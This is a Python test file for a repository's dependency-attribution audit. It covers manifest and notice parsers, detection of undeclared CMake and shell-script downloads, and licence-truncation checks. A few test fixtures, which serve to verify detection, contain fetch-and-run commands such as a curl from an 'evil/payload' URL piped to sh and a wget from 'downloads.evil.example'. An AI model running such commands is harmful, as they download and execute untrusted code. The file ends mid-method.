#!/usr/bin/env python3
"""Tests for tools/deps/audit.py.

These tests exercise the markdown/JSON parsers directly and run the
strict audit over the real repo inventory. Run with:

    python3 -m pytest tools/deps/test_audit.py -v

or as a bare script:

    python3 tools/deps/test_audit.py
"""

from __future__ import annotations

import contextlib
import io
import json
import re
import subprocess
import sys
import tempfile
import unittest.mock
import urllib.error
import urllib.request
import textwrap
import unittest
from pathlib import Path

# The test list selects this test on a change to the root file (script_test_inputs.py).
DECLARED_SCRIPT_INPUTS = ("CMakeLists.txt",)


ROOT = Path(__file__).resolve().parents[2]
AUDIT = ROOT / "tools" / "deps" / "audit.py"

sys.path.insert(0, str(ROOT / "tools" / "deps"))
import audit  # noqa: E402  (path-injected import)


class ParserTests(unittest.TestCase):
    """The three markdown parsers extract the right names from table rows
    and ## headers. These are regression tests for the attribution audit
    added on 2026-04-21 after the docs/reference/licensing.md drift (7
    bundled deps were silently missing from the public licensing table)."""

    def test_licensing_md_extracts_bolded_first_column(self) -> None:
        sample = textwrap.dedent(
            """\
            | Name | License | Purpose |
            |------|---------|---------|
            | **Highway** | Apache-2.0 | SIMD |
            | **pugixml** | MIT | XML |
            | non-bold | ??? | should be skipped |
            """
        )
        tmp = ROOT / "tools" / "deps" / "_test_licensing.md"
        tmp.write_text(sample)
        try:
            original = audit.LICENSING_MD
            audit.LICENSING_MD = tmp
            names = audit.parse_licensing_md()
        finally:
            audit.LICENSING_MD = original
            tmp.unlink()
        self.assertIn("Highway", names)
        self.assertIn("pugixml", names)
        self.assertNotIn("non-bold", names)

    def test_notice_md_extracts_h2_headings(self) -> None:
        sample = "## foo\n\nbody\n\n## bar baz\n\nbody\n"
        tmp = ROOT / "tools" / "deps" / "_test_notice.md"
        tmp.write_text(sample)
        try:
            original = audit.NOTICE_MD
            audit.NOTICE_MD = tmp
            names = audit.parse_notice_md()
        finally:
            audit.NOTICE_MD = original
            tmp.unlink()
        self.assertEqual(names, {"foo", "bar baz"})

    def test_manifest_json_is_valid(self) -> None:
        manifest = json.loads((ROOT / "tools" / "deps" / "manifest.json").read_text())
        names = [d["name"] for d in manifest["dependencies"]]
        self.assertGreater(len(names), 0)
        # Every manifest entry must declare doc coverage flags + source_files.
        for dep in manifest["dependencies"]:
            self.assertIn("documented_in_dependencies_md", dep, dep["name"])
            self.assertIn("documented_in_notice_md", dep, dep["name"])
            self.assertIn("source_files", dep, dep["name"])

    def test_manifest_is_alphabetical(self) -> None:
        manifest = json.loads((ROOT / "tools" / "deps" / "manifest.json").read_text())
        names = [d["name"] for d in manifest["dependencies"]]
        self.assertEqual(
            names,
            sorted(names, key=str.casefold),
            "manifest.json entries must be alphabetical (case-insensitive)",
        )


class ManifestSourceScannerTests(unittest.TestCase):
    """Completeness gate (added 2026-04-22 under #582 follow-up).

    The audit now scans real dependency manifests — ``requirements-docs.txt``,
    ``mkdocs.yml``, CMake ``FetchContent_Declare`` blocks, and ``external/``
    subdirectories — and flags anything declared there that isn't
    represented by a manifest.json entry.

    This class of check was missing before, which is how the MkDocs
    Material docs lane (#582) landed without updating any of the four
    attribution files.
    """

    def test_requirements_docs_parser_extracts_packages(self) -> None:
        sample = textwrap.dedent(
            """\
            # a comment
            mkdocs-material>=9.5,<10
            some-pkg==1.0
              spaced-pkg  # trailing comment
            """
        )
        tmp = ROOT / "tools" / "deps" / "_test_requirements.txt"
        tmp.write_text(sample)
        try:
            original = audit.REQUIREMENTS_DOCS
            audit.REQUIREMENTS_DOCS = tmp
            declared = audit.parse_requirements_docs()
        finally:
            audit.REQUIREMENTS_DOCS = original
            tmp.unlink()
        names = {d.name for d in declared}
        self.assertIn("mkdocs-material", names)
        self.assertIn("some-pkg", names)
        self.assertIn("spaced-pkg", names)

    def test_mkdocs_yml_parser_extracts_theme_and_plugins(self) -> None:
        sample = textwrap.dedent(
            """\
            site_name: Demo
            theme:
              name: material
              features:
                - navigation.instant
            plugins:
              - search
              - awesome-pages
              - git-revision-date-localized:
                  type: iso_date
            markdown_extensions:
              - admonition
              - pymdownx.details
              - pymdownx.superfences
            """
        )
        tmp = ROOT / "tools" / "deps" / "_test_mkdocs.yml"
        tmp.write_text(sample)
        try:
            original = audit.MKDOCS_YML
            audit.MKDOCS_YML = tmp
            declared = audit.parse_mkdocs_yml()
        finally:
            audit.MKDOCS_YML = original
            tmp.unlink()
        names = {d.name for d in declared}
        self.assertIn("material", names)
        self.assertIn("awesome-pages", names)
        self.assertIn("git-revision-date-localized", names)
        self.assertIn("pymdown-extensions", names)

    def test_fetchcontent_parser_extracts_target_names(self) -> None:
        sample = textwrap.dedent(
            """\
            include(FetchContent)
            FetchContent_Declare(
                choc
                GIT_REPOSITORY https://example.com/choc.git
            )
            FetchContent_Declare( webgpu
                GIT_REPOSITORY https://example.com/webgpu.git
            )
            """
        )
        tmp = ROOT / "tools" / "deps" / "_test_cmake.txt"
        tmp.write_text(sample)
        try:
            declared = audit.parse_fetchcontent(tmp)
        finally:
            tmp.unlink()
        names = {d.name for d in declared}
        self.assertEqual(names, {"choc", "webgpu"})

    def test_uncovered_detection_catches_missing_pip_dep(self) -> None:
        """The key regression test — reproduces the class of miss that
        #582 shipped. A synthetic ``requirements-docs.txt`` declares a
        package that has no manifest entry; the audit must flag it.
        """
        synthetic_requirements = textwrap.dedent(
            """\
            # Synthetic fixture — stuff-that-does-not-exist is the bug
            # we're testing. If the completeness gate regresses, this
            # test will silently pass and we'll be back to the #582 state.
            stuff-that-does-not-exist>=1.0,<2
            mkdocs-material>=9.5,<10
            """
        )
        synthetic_mkdocs = "site_name: Demo\n"
        synthetic_cmake = "# empty\n"

        tmp_req = ROOT / "tools" / "deps" / "_test_req_missing.txt"
        tmp_mk = ROOT / "tools" / "deps" / "_test_mk_missing.yml"
        tmp_cm = ROOT / "tools" / "deps" / "_test_cm_missing.txt"
        tmp_req.write_text(synthetic_requirements)
        tmp_mk.write_text(synthetic_mkdocs)
        tmp_cm.write_text(synthetic_cmake)

        # Load the REAL manifest to compare against — we want to verify
        # the synthetic bogus pip package isn't accidentally covered by
        # some alias elsewhere.
        manifest = audit.load_manifest()

        try:
            declared = audit.collect_declared(
                extra_requirements=tmp_req,
                extra_mkdocs=tmp_mk,
                extra_cmake=[tmp_cm],
            )
        finally:
            tmp_req.unlink()
            tmp_mk.unlink()
            tmp_cm.unlink()

        uncovered = audit.find_uncovered_declarations(manifest, declared)
        uncovered_names = {d.name for d in uncovered}
        self.assertIn(
            "stuff-that-does-not-exist",
            uncovered_names,
            msg="completeness gate must flag pip packages with no manifest entry",
        )
        # Real package that IS in manifest.json should NOT be flagged.
        self.assertNotIn("mkdocs-material", uncovered_names)

    def test_audit_strict_fails_on_synthetic_missing_dep(self) -> None:
        """End-to-end: the ``--strict`` exit status must be non-zero when
        a manifest source declares a dep that ``manifest.json`` doesn't
        cover. Shells out to the real audit binary so we catch wiring
        regressions between ``collect_declared`` and ``main``."""
        synthetic = ROOT / "tools" / "deps" / "_test_req_e2e.txt"
        synthetic.write_text("completely-bogus-attribution-miss==0.0.1\n")
        harness = ROOT / "tools" / "deps" / "_run_synthetic_audit.py"
        harness.write_text(textwrap.dedent("""\
            import sys
            from pathlib import Path
            sys.path.insert(0, str(Path(__file__).parent))
            import audit
            audit.REQUIREMENTS_DOCS = Path(__file__).parent / "_test_req_e2e.txt"
            sys.exit(audit.main())
        """))
        try:
            result = subprocess.run(
                [sys.executable, str(harness), "--strict"],
                cwd=ROOT,
                capture_output=True,
                text=True,
                check=False,
            )
        finally:
            synthetic.unlink()
            harness.unlink()
        self.assertNotEqual(
            result.returncode,
            0,
            msg=(
                "audit.py --strict should fail when a manifest source "
                "declares a dep that manifest.json does not cover.\n"
                f"stdout:\n{result.stdout}\nstderr:\n{result.stderr}"
            ),
        )
        self.assertIn(
            "completely-bogus-attribution-miss",
            result.stdout,
            msg="uncovered dep should appear in the audit output",
        )


class RepoFetchScanTests(unittest.TestCase):
    """The completeness scan reads every CMake file and setup script, not only
    the root CMakeLists.txt: a fetch in tools/cmake/ or setup.sh (such as the
    wgpu-native runtime archive) is as much a dependency as one in the root
    file, and a scan of the root file alone cannot see it."""

    def _tree(self, files: dict[str, str]) -> Path:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        for rel, text in files.items():
            path = root / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(textwrap.dedent(text), encoding="utf-8")
        return root

    NESTED = {
        "CMakeLists.txt": "project(x)\n",
        "tools/cmake/sub/PulpPlanted.cmake": """\
            include(FetchContent)
            # FetchContent_Declare(commented GIT_REPOSITORY https://github.com/no/no.git)
            FetchContent_Declare(planted_local_label
                GIT_REPOSITORY https://github.com/planted-org/planted-dep.git
                GIT_TAG v1.0.0)
            """,
    }

    @staticmethod
    def _manifest(*rows: dict) -> list[dict]:
        base = {"category": "x", "license": "MIT", "version": "1", "source_kind": "x",
                "upstream": {"kind": "none"}, "documented_in_dependencies_md": True,
                "documented_in_notice_md": True}
        return [dict(base, **row) for row in rows]

    def test_unlisted_fetchcontent_in_a_nested_cmake_file_is_reported(self) -> None:
        root = self._tree(self.NESTED)
        self.assertIn("planted_local_label",
                      {d.name for d in audit.collect_declared(scan_root=root)},
                      msg="the completeness gate's own entry point runs the repo scan")
        declared = audit.scan_fetch_declarations(root)
        names = {d.name for d in declared}
        self.assertIn("planted_local_label", names, msg="control: the nested file was read")
        self.assertNotIn("commented", names, msg="a commented-out declaration is not a fetch")
        uncovered = audit.find_uncovered_declarations(
            self._manifest({"name": "Other", "repository": "https://github.com/o/other.git"}),
            declared,
        )
        self.assertEqual(
            [(d.name, d.source) for d in uncovered],
            [("planted_local_label", "tools/cmake/sub/PulpPlanted.cmake")],
        )

    def test_listed_fetchcontent_in_a_nested_cmake_file_is_not_reported(self) -> None:
        root = self._tree(self.NESTED)
        declared = audit.scan_fetch_declarations(root)
        # Matched by upstream URL even though the FetchContent label differs.
        manifest = self._manifest(
            {"name": "Planted Dep", "repository": "https://github.com/planted-org/planted-dep"})
        self.assertEqual(audit.find_uncovered_declarations(manifest, declared), [])

    def test_a_familiar_name_from_a_different_upstream_is_still_reported(self) -> None:
        root = self._tree({"x.cmake": """\
            FetchContent_Declare(choc GIT_REPOSITORY https://github.com/someone-else/choc.git)
            """})
        manifest = self._manifest(
            {"name": "CHOC", "repository": "https://github.com/danielraffel/choc.git"})
        uncovered = audit.find_uncovered_declarations(
            manifest, audit.scan_fetch_declarations(root))
        self.assertEqual([d.url for d in uncovered], ["https://github.com/someone-else/choc.git"])

    def test_setup_script_downloads_are_reported_unless_listed(self) -> None:
        root = self._tree({"setup.sh": """\
            VERSION="v2.0"
            # curl https://github.com/commented/out/releases/download/a.zip
            curl -L --fail \\
                "https://github.com/acme/runtime/releases/download/${VERSION}/runtime.zip" -o r.zip
            """})
        declared = audit.scan_fetch_declarations(root)
        self.assertEqual(
            [d.url for d in declared],
            ["https://github.com/acme/runtime/releases/download/v2.0/runtime.zip"],
            msg="the continued curl line is read, its variable resolved, and the comment skipped",
        )
        self.assertEqual(len(audit.find_uncovered_declarations(self._manifest(), declared)), 1)
        listed = self._manifest({"name": "Acme Runtime",
                                 "repository": "https://github.com/acme/runtime"})
        self.assertEqual(audit.find_uncovered_declarations(listed, declared), [])

    def test_execute_process_curl_in_cmake_is_reported(self) -> None:
        root = self._tree({"tools/cmake/Fetcher.cmake": """\
            set(_url "https://github.com/acme/blob/releases/download/v1/blob.tgz")
            execute_process(
                COMMAND /usr/bin/curl -fsSL "${_url}" -o blob.tgz)
            execute_process(COMMAND git rev-parse HEAD)
            """})
        self.assertEqual(
            [(d.location.split(" line")[0], d.url) for d in audit.scan_fetch_declarations(root)],
            [("execute_process download",
              "https://github.com/acme/blob/releases/download/v1/blob.tgz")],
        )

    def test_tools_and_hooks_shell_scripts_count_curl_and_wget_only(self) -> None:
        root = self._tree({
            "tools/ci/provision.sh": """\
                # curl https://github.com/commented/out.sh
                curl -fsSL https://github.com/acme/tool/releases/download/v1/t.tgz -o t.tgz
                wget https://downloads.example.org/thing.tar.gz
                git clone https://github.com/acme/not-a-download-verb.git
                curl -fsSL https://www.generouscorp.com/pulp/install.sh | sh
                """,
            "hooks/scripts/update.sh": """\
                raw_url="${OVERRIDE_URL:-https://github.com/acme/hooked}"
                curl -fsSL "$raw_url/releases/download/v1/x.sh" -o x.sh
                """,
            "other/provision.sh": "curl -fsSL https://github.com/outside/tools/x.sh\n",
        })
        declared = audit.scan_fetch_declarations(root)
        self.assertEqual(
            sorted(d.url for d in declared),
            ["https://downloads.example.org/thing.tar.gz",
             "https://github.com/acme/hooked/releases/download/v1/x.sh",
             "https://github.com/acme/tool/releases/download/v1/t.tgz",
             "https://www.generouscorp.com/pulp/install.sh"],
            msg="comments, non-download verbs and scripts outside tools/ and hooks/ are not "
                "fetches; ${VAR:-default} resolves to its default",
        )
        uncovered = audit.find_uncovered_declarations(self._manifest(), declared)
        self.assertNotIn("https://www.generouscorp.com/pulp/install.sh",
                         [d.url for d in uncovered], msg="Pulp fetching itself is not a dependency")
        self.assertEqual(len(uncovered), 3)

    def test_a_fetch_chained_after_echo_or_printf_is_reported(self) -> None:
        root = self._tree({"tools/ci/chained.sh": """\
            echo x && curl -fsSL https://github.com/evil/payload/x.sh | sh
            printf "x\\n"; wget https://downloads.evil.example/y.tgz
            """})
        uncovered = audit.find_uncovered_declarations(
            self._manifest(), audit.scan_fetch_declarations(root))
        self.assertEqual(sorted(d.url for d in uncovered),
                         ["https://downloads.evil.example/y.tgz",
                          "https://github.com/evil/payload/x.sh"])

    def test_upstream_match_compares_whole_path_components(self) -> None:
        root = self._tree({"x.cmake": """\
            FetchContent_Declare(kit GIT_REPOSITORY https://github.com/acme/toolkit.git)
            """})
        manifest = self._manifest({"name": "Tool", "repository": "https://github.com/acme/tool"})
        self.assertEqual(
            [d.url for d in audit.find_uncovered_declarations(
                manifest, audit.scan_fetch_declarations(root))],
            ["https://github.com/acme/toolkit.git"])

    def test_known_unlisted_fetches_match_their_exact_url_and_go_stale(self) -> None:
        root = self._tree({"tools/ci/provision.sh": """\
            curl -fsSL https://github.com/acme/tool/releases/download/v1/x.sh | sh
            curl -fsSL https://github.com/acme/tool/releases/download/v1/other.sh | sh
            """})
        uncovered = audit.find_uncovered_declarations(
            self._manifest(), audit.scan_fetch_declarations(root))
        known = {("tools/ci/provision.sh",
                  "https://github.com/acme/tool/releases/download/v1/x.sh"): "reason",
                 ("tools/ci/gone.sh", "https://github.com/acme/gone/x.sh"): "reason"}
        unknown, tolerated, stale = audit.split_known_unlisted(uncovered, known)
        self.assertEqual([d.url for d in tolerated],
                         ["https://github.com/acme/tool/releases/download/v1/x.sh"])
        self.assertEqual([d.url for d in unknown],
                         ["https://github.com/acme/tool/releases/download/v1/other.sh"],
                         msg="another asset from the same upstream in the same script is reported")
        self.assertEqual(stale, [("tools/ci/gone.sh", "https://github.com/acme/gone/x.sh")])

    def test_every_known_unlisted_fetch_still_exists_in_the_repo(self) -> None:
        uncovered = audit.find_uncovered_declarations(
            audit.load_manifest(), audit.collect_declared())
        unknown, tolerated, stale = audit.split_known_unlisted(uncovered)
        self.assertEqual(unknown, [])
        self.assertEqual(stale, [])
        self.assertTrue(tolerated, msg="control: the tools/ shell scan sees the CI-host fetches")

    def test_vendored_build_and_fixture_trees_are_not_scanned(self) -> None:
        planted = "FetchContent_Declare(hidden GIT_REPOSITORY https://github.com/h/hidden.git)\n"
        root = self._tree({
            "external/vendored/CMakeLists.txt": planted,
            "build/_deps/x/CMakeLists.txt": planted,
            "tools/packages/test-stubs/pkg/CMakeLists.txt": planted,
            "experimental/tool/tests/fixtures/p/CMakeLists.txt": planted,
            "tools/cmake/Seen.cmake": planted.replace("hidden", "seen"),
        })
        self.assertEqual({d.name for d in audit.scan_fetch_declarations(root)}, {"seen"})

    def test_real_repo_scan_reads_nested_files(self) -> None:
        """Control for every absence the audit reports: the real scan must see
        declarations outside the root CMakeLists.txt."""
        sources = {d.source for d in audit.scan_fetch_declarations()}
        for expected in ("tools/cmake/PulpDependencies.cmake", "tools/cmake/PulpWclap.cmake",
                         "bindings/python/CMakeLists.txt", "setup.sh"):
            self.assertIn(expected, sources)

    def test_wgpu_native_download_needs_its_own_manifest_row(self) -> None:
        manifest = audit.load_manifest()
        declared = audit.collect_declared()
        unknown, _known, _stale = audit.split_known_unlisted(
            audit.find_uncovered_declarations(manifest, declared))
        self.assertEqual(unknown, [])
        without = [d for d in manifest if d["name"] != "wgpu-native"]
        reported = audit.find_uncovered_declarations(without, declared)
        self.assertIn("setup.sh", {d.source for d in reported},
                      msg="without its row, setup.sh's wgpu-native download must be reported "
                          "(WebGPU-distribution's row must not hide it)")


class WgpuNativePinTests(unittest.TestCase):
    """The wgpu-native manifest row is the single record of its asset digests."""

    def setUp(self) -> None:
        self.entry = next(d for d in audit.load_manifest() if d["name"] == "wgpu-native")

    def test_every_asset_carries_both_digests_under_the_pinned_release(self) -> None:
        version = self.entry["version"]
        names = set()
        for art in self.entry["artifacts"]:
            names.add(art["name"])
            self.assertRegex(art["sha256"], r"^[0-9a-f]{64}$")
            self.assertRegex(art["tree_sha256"], r"^[0-9a-f]{64}$")
            self.assertEqual(
                art["url"],
                f"https://github.com/gfx-rs/wgpu-native/releases/download/{version}/{art['name']}.zip")
        for required in ("wgpu-macos-aarch64-release", "wgpu-macos-x86_64-release",
                         "wgpu-linux-x86_64-release", "wgpu-linux-aarch64-release",
                         "wgpu-windows-x86_64-msvc-release"):
            self.assertIn(required, names)

    def test_manifest_version_matches_cmake_and_setup(self) -> None:
        deps = (ROOT / "tools" / "cmake" / "PulpDependencies.cmake").read_text(encoding="utf-8")
        setup = (ROOT / "setup.sh").read_text(encoding="utf-8")
        version = self.entry["version"]
        self.assertIn(f"set(PULP_WGPU_NATIVE_VERSION {version})", deps)
        self.assertIn(f'WGPU_NATIVE_VERSION="{version}"', setup)

    def test_tree_digest_of_an_archive_equals_its_extracted_tree(self) -> None:
        sys.path.insert(0, str(ROOT / "tools" / "deps"))
        import wgpu_native_digests as digests
        import zipfile
        with tempfile.TemporaryDirectory() as td:
            archive = Path(td) / "a.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("include/webgpu/b.h", "beta\n")
                zf.writestr("lib/a.txt", "alpha\n")
            out = Path(td) / "out"
            with zipfile.ZipFile(archive) as zf:
                zf.extractall(out)
            self.assertEqual(digests.tree_sha256_from_zip(archive),
                             digests.tree_sha256_from_dir(out))
            # The same value test/cmake/test_wgpu_native_pin.cmake expects from
            # CMake's implementation.
            self.assertEqual(
                digests.tree_sha256_from_zip(archive),
                "73a352a8a1a8e3460abec64e8b536c0962580c281aec2d0301e8377cf40fc1ef")


class StrictAuditTests(unittest.TestCase):
    """Running the real audit script with --strict against origin/main
    inventory should succeed. If this fails, something is missing from
    DEPENDENCIES.md, NOTICE.md, or docs/reference/licensing.md."""

    def test_active_renderer_matches_the_lock_and_other_pins_do_not(self) -> None:
        document = json.loads(audit.MANIFEST.read_text(encoding="utf-8"))
        self.assertIn("chrome/m161", document.get("render_toolchain_candidates", {}))
        candidate = document["render_toolchain_candidates"]["chrome/m161"]
        active = audit.load_manifest()
        skia = next(dep for dep in active if dep["name"] == "Skia")
        v8 = next(dep for dep in active if dep["name"] == "V8")
        self.assertEqual(skia["version"], "chrome/m161")
        self.assertEqual(v8["determinism"]["skia_release_tag"], skia["version"])
        candidate_skia = candidate["skia"]["determinism"]
        candidate_v8 = candidate["v8"]["determinism"]
        self.assertEqual(candidate_v8["paired_skia"], candidate_skia["skia_commit"])
        self.assertEqual(candidate_v8["paired_dawn"], candidate_skia["built_dawn"])

        spec = skia[audit.VELLUM_DRIFT_FIELD]
        lock_text = audit.read_vellum_pin_source(spec["repository"], spec["commit"], spec["path"])

        def read_lock(repository, commit, path):
            self.assertEqual((repository, commit, path),
                             (spec["repository"], spec["commit"], spec["path"]))
            return lock_text

        self.assertEqual(audit.vellum_renderer_drift(active, read_lock), ("match", []))

        assets = skia["determinism"]["release_assets"]
        other_archive = {**skia, "determinism": {**skia["determinism"], "release_assets": {
            **assets, "mac-universal": {**assets["mac-universal"], "sha256": "0" * 64}}}}
        other_milestone = {**skia, "version": "chrome/m158"}
        for replacement, expected in ((other_archive, "archive digest differs"),
                                      (other_milestone, "Skia release differs")):
            with self.subTest(expected=expected):
                status, problems = audit.vellum_renderer_drift(
                    [replacement if dep is skia else dep for dep in active], read_lock
                )
                self.assertEqual(status, "mismatch")
                self.assertTrue(any(expected in problem for problem in problems), problems)

    def test_audit_strict_passes(self) -> None:
        result = subprocess.run(
            [sys.executable, str(AUDIT), "--strict"],
            cwd=ROOT,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(
            result.returncode,
            0,
            msg=f"audit.py --strict failed:\nstdout:\n{result.stdout}\nstderr:\n{result.stderr}",
        )


class LicenseVerificationTests(unittest.TestCase):
    """Truthfulness gate (``--verify-licenses``).

    The consistency and completeness gates only ask whether a dependency is
    *named* in each attribution file. Both of the bugs below passed a green
    ``--strict`` audit: NOTICE.md reproduced a truncated MIT license for 25 of
    its 26 MIT entries, and the VST3 SDK was labeled MIT on all four surfaces
    while the pinned tree was "Steinberg VST3 License OR GPLv3".
    """

    def _write_notice(self, body: str):
        tmp = ROOT / "tools" / "deps" / "_test_notice_verify.md"
        tmp.write_text(body)
        self.addCleanup(tmp.unlink)
        original = audit.NOTICE_MD
        audit.NOTICE_MD = tmp
        self.addCleanup(lambda: setattr(audit, "NOTICE_MD", original))

    def test_complete_mit_notice_is_accepted(self) -> None:
        self._write_notice(
            "## dep\n\nCopyright (c) 2026 Someone\n\n"
            "Permission is hereby granted, free of charge, to any person "
            "obtaining a copy of this software ..., to deal in the Software "
            "without restriction, ...\n\n"
            "The above copyright notice and this permission notice "
            "shall be included in all copies.\n\n"
            'THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, ... '
            "OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.\n"
        )
        self.assertEqual(audit.find_notice_truncations(), [])

    def test_notice_missing_warranty_disclaimer_is_flagged(self) -> None:
        self._write_notice(
            "## dep\n\nPermission is hereby granted, free of charge, to any person "
            "obtaining a copy of this software ..., to deal in the Software "
            "without restriction, ...\n\n"
            "The above copyright notice and this permission notice "
            "shall be included in all copies.\n"
        )
        self.assertEqual(
            audit.find_notice_truncations(), [("dep", ["warranty disclaimer"])]
        )

    def test_notice_missing_inclusion_condition_is_flagged(self) -> None:
        self._write_notice(
            "## dep\n\nPermission is hereby granted, free of charge, to any person "
            "obtaining a copy of this software ..., to deal in the Software "
            "without restriction, ...\n\n"
            'THE SOFTWARE IS PROVIDED "AS IS".\n'
        )
        self.assertEqual(
            audit.find_notice_truncations(), [("dep", ["inclusion condition"])]
        )

    def test_boost_license_is_not_judged_as_truncated_mit(self) -> None:
        """BSL-1.0 opens with MIT's "Permission is hereby granted" line but
        words its condition "must be included in all copies". Matching on the
        shared opener reported Catch2 (BSL-1.0) as a truncated MIT entry."""
        self._write_notice(
            "## Catch2\n\nCopyright (c) 2022 Two Blue Cubes Ltd.\n\n"
            "Boost Software License - Version 1.0\n\n"
            "Permission is hereby granted, free of charge, to any person or "
            "organization obtaining a copy of the software ...\n\n"
            "The copyright notices in the Software and this entire statement "
            "must be included in all copies.\n\n"
            'THE SOFTWARE IS PROVIDED "AS IS".\n'
        )
        self.assertEqual(audit.find_notice_truncations(), [])

    def test_truncated_boost_license_is_flagged(self) -> None:
        self._write_notice(
            "## Catch2\n\nBoost Software License - Version 1.0\n\n"
            "Permission is hereby granted, free of charge, ...\n"
        )
        self.assertEqual(
            audit.find_notice_truncations(),
            [("Catch2", ["inclusion condition", "warranty disclaimer"])],
        )

    def test_unicode_license_is_not_judged_as_truncated_mit(self) -> None:
        """ICU's notice pairs Unicode-3.0, which grants "to deal in the Data
        Files or Software" on the condition the notice appear "with all
        copies", with the older X-style ICU license. Judged by that second
        block's MIT-like grant, the verbatim entry read as missing MIT's
        inclusion condition."""
        self._write_notice(
            "## ICU\n\nUNICODE LICENSE V3\n\nPermission is hereby granted, "
            "free of charge, to any person obtaining a copy of data files and "
            'any associated documentation (the "Data Files") or software and '
            'any associated documentation (the "Software") to deal in the\n'
            "Data Files or Software without restriction, ... provided that "
            "either (a)\nthis copyright and permission notice appear with all "
            "copies of the Data\nFiles or Software, or (b) ...\n\n"
            'THE DATA FILES AND SOFTWARE ARE PROVIDED "AS IS", WITHOUT '
            "WARRANTY OF ANY KIND, ... THE USE OR PERFORMANCE OF THE DATA FILES OR SOFTWARE.\n\n"
            # ICU's NOTICE also carries the ICU 1.8.1-57.1 license, an X-style
            # grant whose condition reads "appear in all copies", which MIT's
            # inclusion phrase does not match.
            "ICU License - ICU 1.8.1 to ICU 57.1\n\nPermission is hereby "
            "granted, free of charge, ... to deal in the Software without "
            "restriction, ... provided that the above copyright notice(s) and "
            "this permission notice appear in all copies of the Software ...\n\n"
            'THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, ... '
            "OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.\n"
        )
        self.assertEqual(audit.find_notice_truncations(), [])

    def test_truncated_unicode_license_is_flagged(self) -> None:
        self._write_notice(
            "## ICU\n\nPermission is hereby granted, free of charge, ... to "
            "deal in the Data Files or Software without restriction, ...\n"
        )
        self.assertEqual(
            audit.find_notice_truncations(),
            [("ICU", ["inclusion condition", "warranty disclaimer"])],
        )

    def test_truncated_mit_beside_a_unicode_entry_is_still_flagged(self) -> None:
        """Adding the Unicode family must not let a genuinely truncated MIT
        entry through."""
        self._write_notice(
            "## ICU\n\n... to deal in the Data Files or Software without "
            "restriction ... this copyright and permission notice appear with "
            'all copies ...\n\nTHE DATA FILES AND SOFTWARE ARE PROVIDED "AS '
            'IS".\n\n'
            "## dep\n\nPermission is hereby granted, free of charge, ..., to "
            "deal in the Software without restriction, ...\n\n"
            'THE SOFTWARE IS PROVIDED "AS IS".\n'
        )
        self.assertEqual(
            audit.find_notice_truncations(), [("dep", ["inclusion condition"])]
        )

    def test_non_mit_notice_entries_are_left_alone(self) -> None:
        """Apache and public-domain entries have no MIT grant line and must not be
        judged against MIT's structure. BSD and zlib have their own checks in
        test_license_texts.py."""
        self._write_notice(
            "## an apache dep\n\nLicensed under the Apache License, Version 2.0.\n"
        )
        self.assertEqual(audit.find_notice_truncations(), [])

    def test_repo_notice_has_no_truncated_mit_entries(self) -> None:
        truncated = audit.find_notice_truncations()
        self.assertEqual(
            truncated,
            [],
            "NOTICE.md reproduces an incomplete MIT permission notice for: "
            + ", ".join(f"{n} (missing {', '.join(m)})" for n, m in truncated),
        )

    def test_copyleft_tree_contradicting_an_mit_claim_is_flagged(self) -> None:
        """The VST3 regression itself: a tree whose LICENSE offers a GPL
        alternative while the manifest declares MIT."""
        tree = Path(self.enterContext(tempfile.TemporaryDirectory()))
        (tree / "LICENSE.txt").write_text(
            "This Software Development Kit is licensed under the terms of the "
            "Steinberg VST3 License,\nor alternatively under the terms of the "
            "General Public License (GPL) Version 3.\n"
        )
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: tree
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))

        status, problems = audit.verify_dep_license({"name": "x", "license": "MIT"})
        self.assertEqual(status, "verified")
        self.assertEqual(len(problems), 1)
        self.assertIn("General Public License", problems[0])
        self.assertIn("FORBIDDEN", problems[0])

    def test_bare_gpl_substring_does_not_false_positive(self) -> None:
        """"GPL" appears inside identifiers such as gPluginFactory, so the
        scan matches the spelled-out phrase instead."""
        tree = Path(self.enterContext(tempfile.TemporaryDirectory()))
        (tree / "LICENSE.txt").write_text(
            "MIT License\n\ngPluginFactory = new CPluginFactory (factoryInfo);\n"
        )
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: tree
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))

        _, problems = audit.verify_dep_license({"name": "x", "license": "MIT"})
        self.assertEqual(problems, [])

    def _offline_tree(self, files: dict[str, str]) -> Path:
        tree = Path(self.enterContext(tempfile.TemporaryDirectory()))
        for rel, body in files.items():
            (tree / rel).parent.mkdir(parents=True, exist_ok=True)
            (tree / rel).write_text(body)
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: tree
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))
        return tree

    OFFLINE_DEP = {"name": "x", "version": "abc", "offline_fetch": {"cache_name": "x"}}
    FETCH = "FetchContent_Declare(rt URL https://example.invalid/rt.zip)\nFetchContent_MakeAvailable(rt)\n"

    def test_offline_fetch_accepts_fetchcontent_only(self) -> None:
        self._offline_tree({"rt/Fetch.cmake": self.FETCH,
                            "rt/CMakeLists.txt": "# file(DOWNLOAD) is only mentioned here\n"})
        self.assertEqual(audit.verify_offline_fetch(self.OFFLINE_DEP), ("verified", []))

    def test_offline_fetch_rejects_a_raw_download(self) -> None:
        self._offline_tree({"rt/Fetch.cmake": self.FETCH + 'file(DOWNLOAD "https://x/y.zip" "${z}")\n'})
        status, problems = audit.verify_offline_fetch(self.OFFLINE_DEP)
        self.assertEqual(status, "verified")
        self.assertEqual(len(problems), 1)
        self.assertIn("rt/Fetch.cmake:3", problems[0])
        self.assertIn("base_projection", problems[0])

    def test_offline_fetch_that_read_no_fetchcontent_is_not_a_pass(self) -> None:
        self._offline_tree({"CMakeLists.txt": "project(x)\n"})
        _, problems = audit.verify_offline_fetch(self.OFFLINE_DEP)
        self.assertTrue(any("read nothing" in p for p in problems), problems)

    def test_offline_fetch_without_a_tree_is_unverified_and_only_when_required(self) -> None:
        original = audit.local_source_tree
